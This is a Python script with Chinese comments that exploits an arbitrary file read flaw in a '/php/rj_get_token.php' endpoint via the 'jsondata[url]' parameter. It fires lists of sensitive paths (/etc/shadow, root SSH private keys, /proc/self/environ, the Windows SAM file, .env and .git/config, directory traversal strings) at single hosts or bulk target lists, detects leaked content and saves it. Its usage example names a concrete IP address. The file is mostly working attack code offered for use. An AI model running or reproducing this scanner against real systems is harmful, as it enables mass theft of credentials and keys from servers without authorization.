import requests
import argparse
import sys
import threading
import queue
import time
from urllib.parse import urljoin, urlparse
from concurrent.futures import ThreadPoolExecutor, as_completed


class ArbitraryFileReadTester:
    def __init__(self, timeout=10, threads=10):
        """
        初始化任意文件读取漏洞检测器

        参数:
        timeout: 请求超时时间
        threads: 线程数量
        """
        self.timeout = timeout
        self.threads = threads
        self.session = requests.Session()
        self.session.verify = False

        # 设置请求头
        self.headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/57.0.2021.49 Safari/537.36',
            'Content-Type': 'application/x-www-form-urlencoded',
        }

        # 常见的敏感文件列表
        self.sensitive_files = {
            'linux': [
                '/etc/passwd',
                '/etc/shadow',
                '/etc/hosts',
                '/etc/group',
                '/etc/hostname',
                '/etc/issue',
                '/etc/motd',
                '/proc/version',
                '/proc/self/environ',
                '/root/.bash_history',
                '/root/.ssh/id_rsa',
                '/root/.ssh/authorized_keys',
            ],
            'windows': [
                'c:/windows/win.ini',
                'c:/windows/system.ini',
                'c:/boot.ini',
                'c:/windows/repair/sam',
                'c:/windows/system32/config/SYSTEM',
                'c:/windows/system32/config/SOFTWARE',
            ],
            'web_config': [
                '../../../../etc/passwd',
                '../../../etc/passwd',
                '../etc/passwd',
                '..\..\..\..\windows\win.ini',
                'config.php',
                'database.php',
                '.env',
                '.git/config',
                'WEB-INF/web.xml',
                'WEB-INF/classes/applicationContext.xml',
            ],
            'logs': [
                '../../../../var/log/auth.log',
                '../../../../var/log/syslog',
                '../logs/access.log',
                '../logs/error.log',
                'phpinfo.php',
                'test.php',
            ]
        }

    def normalize_url(self, url):
        """规范化URL"""
        url = url.strip()
        if not url.startswith(('http://', 'https://')):
            url = 'http://' + url
        return url.rstrip('/')

    def test_file_read(self, target_url, file_path):
        """
        测试文件读取漏洞

        参数:
        target_url: 目标URL
        file_path: 要读取的文件路径

        返回:
        (是否成功, 响应内容, 文件路径, 状态码) 元组
        """
        try:
            url = self.normalize_url(target_url) + "/php/rj_get_token.php"

            # 构造POST数据
            data = {
                'jsondata[url]': file_path
            }

            # 发送请求
            response = self.session.post(
                url,
                headers=self.headers,
                data=data,
                timeout=self.timeout,
                allow_redirects=False
            )

            response.encoding = 'utf-8'

            # 分析响应
            if response.status_code == 200:
                content = response.text.strip()

                # 检查响应是否包含文件内容特征
                is_vulnerable = self.is_file_content(content, file_path)

                if is_vulnerable:
                    return True, content, file_path, response.status_code
                else:
                    return False, content, file_path, response.status_code
            else:
                return False, "", file_path, response.status_code

        except requests.exceptions.Timeout:
            return False, "Timeout", file_path, 0
        except requests.exceptions.ConnectionError:
            return False, "Connection failed", file_path, 0
        except Exception as e:
            return False, f"Error: {str(e)[:50]}", file_path, 0

    def is_file_content(self, content, file_path):
        """
        判断响应内容是否为文件内容

        参数:
        content: 响应内容
        file_path: 文件路径

        返回:
        bool: 是否为文件内容
        """
        if not content or len(content.strip()) == 0:
            return False

        # 检查常见的文件特征
        content_lower = content.lower()

        # 检查/etc/passwd特征
        if 'passwd' in file_path.lower() or 'shadow' in file_path.lower():
            if 'root:' in content or 'bin/' in content or 'daemon:' in content:
                return True

        # 检查Windows配置文件特征
        if 'win.ini' in file_path.lower():
            if '[fonts]' in content or '[extensions]' in content:
                return True

        # 检查web配置文件特征
        if '.php' in file_path.lower() and '<?php' in content:
            return True

        # 检查JSON配置文件特征
        if ('.json' in file_path.lower() or '.env' in file_path.lower() or
                'config' in file_path.lower()):
            if '{' in content or '=' in content or ':' in content:
                return True

        # 检查日志文件特征
        if '.log' in file_path.lower():
            if 'GET ' in content or 'POST ' in content or 'HTTP/' in content:
                return True

        # 通用特征检查
        suspicious_patterns = [
            'password', 'username', 'database', 'host', 'port',
            'admin', 'root', 'secret', 'key', 'token', 'api',
            '<?php', '<?=', '<%@', '<%', 'sql_',
            'linux', 'unix', 'windows', 'system',
            'localhost', '127.0.0.1', '0.0.0.0'
        ]

        for pattern in suspicious_patterns:
            if pattern in content_lower and len(content) > 20:
                return True

        # 如果内容长度合适且不是HTML/错误页面
        if (len(content) > 50 and
                not content.startswith('<!DOCTYPE') and
                not content.startswith('<html') and
                '<script' not in content_lower and
                'error' not in content_lower[:100] and
                'not found' not in content_lower[:100]):
            return True

        return False

    def scan_single_target(self, target, custom_files=None, show_details=False):
        """
        扫描单个目标

        参数:
        target: 目标URL
        custom_files: 自定义文件列表
        show_details: 是否显示详细信息

        返回:
        扫描结果列表
        """
        print(f"[*] 正在扫描: {target}")
        results = []

        # 准备要测试的文件列表
        test_files = []

        if custom_files:
            test_files.extend(custom_files)
        else:
            # 使用内置的敏感文件列表
            for os_type, files in self.sensitive_files.items():
                test_files.extend(files)

        # 去重
        test_files = list(set(test_files))

        print(f"[*] 测试 {len(test_files)} 个敏感文件...")

        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            # 提交所有测试任务
            future_to_file = {
                executor.submit(self.test_file_read, target, file_path): file_path
                for file_path in test_files
            }

            # 处理结果
            for future in as_completed(future_to_file):
                file_path = future_to_file[future]
                try:
                    is_vulnerable, content, tested_path, status_code = future.result(timeout=self.timeout + 5)

                    if is_vulnerable:
                        result = {
                            'target': target,
                            'file_path': tested_path,
                            'status_code': status_code,
                            'content_preview': content[:200] + "..." if len(content) > 200 else content,
                            'content_length': len(content)
                        }
                        results.append(result)

                        if show_details:
                            print(f"[+] 发现漏洞! 文件: {tested_path}")
                            print(f"    状态码: {status_code}")
                            print(f"    内容预览: {result['content_preview']}")
                            print("-" * 60)
                        else:
                            print(f"[+] {target} - 可读取: {tested_path}")

                except Exception as e:
                    if show_details:
                        print(f"[-] 测试文件 {file_path} 时出错: {e}")

        return results

    def load_custom_files(self, filename):
        """从文件加载自定义文件列表"""
        files = []
        try:
            with open(filename, 'r', encoding='utf-8') as f:
                for line in f:
                    line = line.strip()
                    if line and not line.startswith('#'):
                        files.append(line)
        except Exception as e:
            print(f"[!] 读取文件错误: {e}")
        return files


def main():
    # 创建命令行参数解析器
    parser = argparse.ArgumentParser(
        description="任意文件读取漏洞检测器 - 针对rj_get_token.php的漏洞",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
使用示例:
  python file_read_scanner.py -u http://47.108.50.64
  python file_read_scanner.py -u http://target.com -f custom_files.txt
  python file_read_scanner.py -u http://target.com -d
  python file_read_scanner.py -f targets.txt -t 20 -T 15

漏洞特征:
  - 端点: /php/rj_get_token.php
  - 参数: jsondata[url]=文件名
  - 类型: 任意文件读取
        """
    )

    # 添加参数
    parser.add_argument('-u', '--url', dest='url', type=str, help='目标URL')
    parser.add_argument('-f', '--target-file', dest='target_file', type=str, help='目标文件（每行一个URL）')
    parser.add_argument('-c', '--custom-files', dest='custom_files', type=str, help='自定义文件列表文件')
    parser.add_argument('-t', '--threads', dest='threads', type=int, default=10,
                        help='线程数（默认: 10）')
    parser.add_argument('-T', '--timeout', dest='timeout', type=int, default=10,
                        help='超时时间秒（默认: 10）')
    parser.add_argument('-d', '--detailed', dest='detailed', action='store_true',
                        help='显示详细输出')
    parser.add_argument('-o', '--output', dest='output', type=str,
                        help='结果保存到文件')

    # 解析参数
    args = parser.parse_args()

    if not args.url and not args.target_file:
        parser.print_help()
        print("\n[!] 请提供目标URL或目标文件")
        sys.exit(1)

    # 创建扫描器
    scanner = ArbitraryFileReadTester(timeout=args.timeout, threads=args.threads)

    targets = []

    # 处理目标
    if args.url:
        targets.append(args.url)

    if args.target_file:
        file_targets = scanner.load_custom_files(args.target_file)
        if file_targets:
            targets.extend(file_targets)
        else:
            print(f"[!] 文件 {args.target_file} 中没有找到有效目标")

    if not targets:
        print("[!] 没有有效目标")
        sys.exit(1)

    # 加载自定义文件列表
    custom_files = None
    if args.custom_files:
        custom_files = scanner.load_custom_files(args.custom_files)
        print(f"[*] 加载了 {len(custom_files)} 个自定义文件")

    print(f"[*] 开始扫描 {len(targets)} 个目标")
    print(f"[*] 线程数: {args.threads}, 超时: {args.timeout}秒")
    print("=" * 80)

    # 执行扫描
    all_results = []
    start_time = time.time()

    for target in targets:
        results = scanner.scan_single_target(target, custom_files, args.detailed)
        all_results.extend(results)

    end_time = time.time()

    # 统计结果
    print("\n" + "=" * 80)
    print("[*] 扫描完成")
    print(f"[*] 耗时: {end_time - start_time:.2f}秒")
    print(f"[*] 扫描目标: {len(targets)} 个")
    print(f"[*] 发现漏洞: {len(all_results)} 个")

    # 显示汇总结果
    if all_results:
        print("\n[*] 汇总结果:")
        print("-" * 80)
        for result in all_results:
            print(f"[+] {result['target']}")
            print(f"    可读取文件: {result['file_path']}")
            print(f"    状态码: {result['status_code']}")
            print(f"    内容长度: {result['content_length']} 字符")
            print(f"    内容预览: {result['content_preview']}")
            print("-" * 40)

    # 保存结果
    if args.output and all_results:
        try:
            with open(args.output, 'w', encoding='utf-8') as f:
                f.write("任意文件读取漏洞扫描结果\n")
                f.write("=" * 60 + "\n")
                f.write(f"扫描时间: {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
                f.write(f"目标数量: {len(targets)}\n")
                f.write(f"发现漏洞: {len(all_results)}\n\n")

                for result in all_results:
                    f.write(f"目标: {result['target']}\n")
                    f.write(f"文件: {result['file_path']}\n")
                    f.write(f"状态码: {result['status_code']}\n")
                    f.write(f"内容: {result['content_preview']}\n")
                    f.write("-" * 50 + "\n")

            print(f"[*] 结果已保存到: {args.output}")
        except Exception as e:
            print(f"[!] 保存结果失败: {e}")


if __name__ == "__main__":
    banner = """
    ╔═══════════════════════════════════════════════════════╗
    ║    任意文件读取漏洞扫描器 - rj_get_token.php检测      ║
    ║    目标: /php/rj_get_token.php                        ║
    ║    参数: jsondata[url]=文件名                         ║
    ║    作者: 安全研究员                                   ║
    ╚═══════════════════════════════════════════════════════╝
    """
    print(banner)

    try:
        main()
    except KeyboardInterrupt:
        print("\n[!] 扫描被用户中断")
        sys.exit(0)
    except Exception as e:
        print(f"[!] 程序运行错误: {e}")
        sys.exit(1)